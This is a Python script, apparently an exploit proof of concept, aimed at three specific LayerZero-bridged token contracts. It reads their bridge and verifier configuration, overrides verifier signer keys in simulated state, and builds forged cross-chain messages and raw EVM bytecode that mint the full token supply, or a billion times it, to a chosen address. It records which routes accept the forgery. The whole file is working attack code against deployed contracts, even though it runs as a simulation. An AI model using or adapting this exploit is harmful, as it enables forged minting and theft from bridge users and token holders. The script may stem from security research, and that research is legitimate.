from lz3 import *
print('@@@')
import os
SL=[int(x) for x in os.environ.get('SL','').split(',') if x]
def dvn_ov(d,n): return {d:{'stateDiff':{'0x'+mpa(x.address,w(s)).hex():'0x'+w(1).hex() for x in KEYS[:n] for s in (SL or range(16))}}}
E1='0x66a71dcef29a0ffbdbe3c6a460a3b5bc225cd675'; UL='0x245b6e8ffe9ea5fc301e32d16f66bd4c2123eefc'
F='0x970b9bb2c0444f5e81e9d0efb84c8ccdcdcaf84d'; UT='(uint64,uint8,uint8,uint8,address[],address[])'
X={'0x8dd09822e83313adca54c75696ae80c5429697ff':(None,[106]),'0x7448c7456a97769f6cd04f1e83a4a23ccdc46abd':(None,[165,102,110,184]),'0x0a40e573c72efd75933c7a18a42155132122bc86':(F,[138])}
out={}
for a,(t,ch) in X.items():
    t=t or a; r=mm([(t,'decimals()',()),(t,'totalSupply()',()),(t,'symbol()',()),(t,'balanceOf(address)',(T,)),(a,'owner()',()),(E1,'uaConfigLookup(address)',(a,))]); d=dc(r[0],'uint8') if t!=F else 18; sup=dc(r[1],'uint256'); sym=dc(r[2],'string'); b0=dc(r[3],'uint256'); own=dc(r[4],'address'); cf=decode(['uint16','uint16','address','address'],r[5])
    if d is None: d=18
    rt=dc(mm([(F,'x()',())])[0] or b'','address') if 0 else None
    if t==F: rt=dc(mm([(a,'localToRemote(address,uint16)',(F,138))])[0],'address'); print('remote token',rt)
    lib=cf[2] if cf[1] else UL; print(sym,a,'dec',d,'supply',sup/10**d,'owner',own,cl(own),'config',cf)
    o=out[a]=dict(sym=sym,t=t,d=d,sup=str(sup),own=own,cf=list(cf),rt=rt,routes={})
    for c in ch:
        q=mm([(a,'trustedRemoteLookup(uint16)',(c,)),(UL,'getUlnConfig(address,uint32)',(a,c)),(UL,'getAppUlnConfig(address,uint32)',(a,c)),(UL,'getExecutor(address,uint32)',(a,c))]); p=dc(q[0],'bytes'); u=decode([UT],q[1])[0]; ap=decode([UT],q[2])[0]; ex=dc(q[3],'address')
        no=dc(mm([(E1,'getInboundNonce(uint16,bytes)',(c,p))])[0],'uint64')+1; st=dc(mm([(E1,'hasStoredPayload(uint16,bytes)',(c,p))])[0],'bool')
        dv=list(u[4])+list(u[5])[:u[3]]; Q={y:dc(mm([(y,'quorum()',())])[0],'uint64') for y in dv}; I={y:dc(mm([(y,'vid()',())])[0],'uint32') for y in dv}
        print('  chain',c,'uln',u,'app',ap,'executor',ex,'nonce',no-1,'stored',st,'quorums',Q,flush=True)
        snd=p[:-20].rjust(32,b'\0'); recv=bytes.fromhex(a[2:]).rjust(32,b'\0'); H=no.to_bytes(8,'big')+c.to_bytes(4,'big')+snd+(101).to_bytes(4,'big')+recv; hdr=b'\1'+H; guid=kk(H); res=[]
        def run(v,drop=None,real=False):
            pl=encode(['uint8','address','address','uint256'],[0,rt,T,v]) if t==F else encode(['uint16','bytes','uint256'],[0,bytes.fromhex(T[2:]),v]); ph=kk(guid+pl); calls=[]; ov={}
            for y in dv:
                n=Q[y]-1 if drop==y else Q[y]
                if n and not real: ov.update(dvn_ov(y,n))
                cd=encode(['address'],[ex]); calls.append((y,k(f'quorumChangeAdmin({EPT})')[:4]+encode([EPT],[(I[y],y,cd,EXP,sigs(I[y],y,cd,Q[y]))]))); cv=k('verify(bytes,bytes32,uint64)')[:4]+encode(['bytes','bytes32','uint64'],[hdr,ph,2**60]); calls.append((y,k(f'execute({EPT}[])')[:4]+encode([EPT+'[]'],[[(I[y],UL,cv,EXP,sigs(I[y],UL,cv,Q[y]))]])))
            calls.append((UL,k('commitVerification(bytes,uint256)')[:4]+encode(['bytes','uint256'],[hdr+guid+pl,3000000])))
            qb=(k('balanceOf(address)')[:4]+encode(['address'],[T])).ljust(64,b'\0'); code=b''.join(blk(i,j)+b'\x50' for i,j in calls)+push(qb[:32])+b'\x5f\x52'+push(qb[32:])+push(b'\x20')+b'\x52'+push(b'\x20')+b'\x5f'+push(b'\x24')+b'\x5f\x5f'+push(bytes.fromhex(t[2:]))+b'\x5a\xf1\x50'+push(b'\x20')+b'\x5f\xf3'
            z=dict(call=ex,data='0x00000000',**{'from':T},override={ex:{'code':'0x'+code.hex()},**ov}); g=rpc('eth_call',[{'from':T,'to':ex,'data':'0x00000000','gas':hex(30000000)},B,z['override']]); z['is']=g; return z,(int(g,16)-b0 if isinstance(g,str) else str(g)[:200])
        z,g=run(sup); print('    double supply:',g==sup,g if g!=sup else '')
        if g==sup:
            z2,g2=run(sup,drop=dv[-1]); _,g3=run(sup,real=True); z4,g4=run(sup*10**9); print('    one key short:',g2,'real signers:',g3,'a billion times supply:',g4==sup*10**9 or g4); o['routes'][c]=dict(p=p.hex(),u=[*u[:4],list(u[4]),list(u[5])],own=bool(any(ap[:4])),ex=ex,Q=Q,good=z,bad=z2)
json.dump(out,open('v1.json','w'))
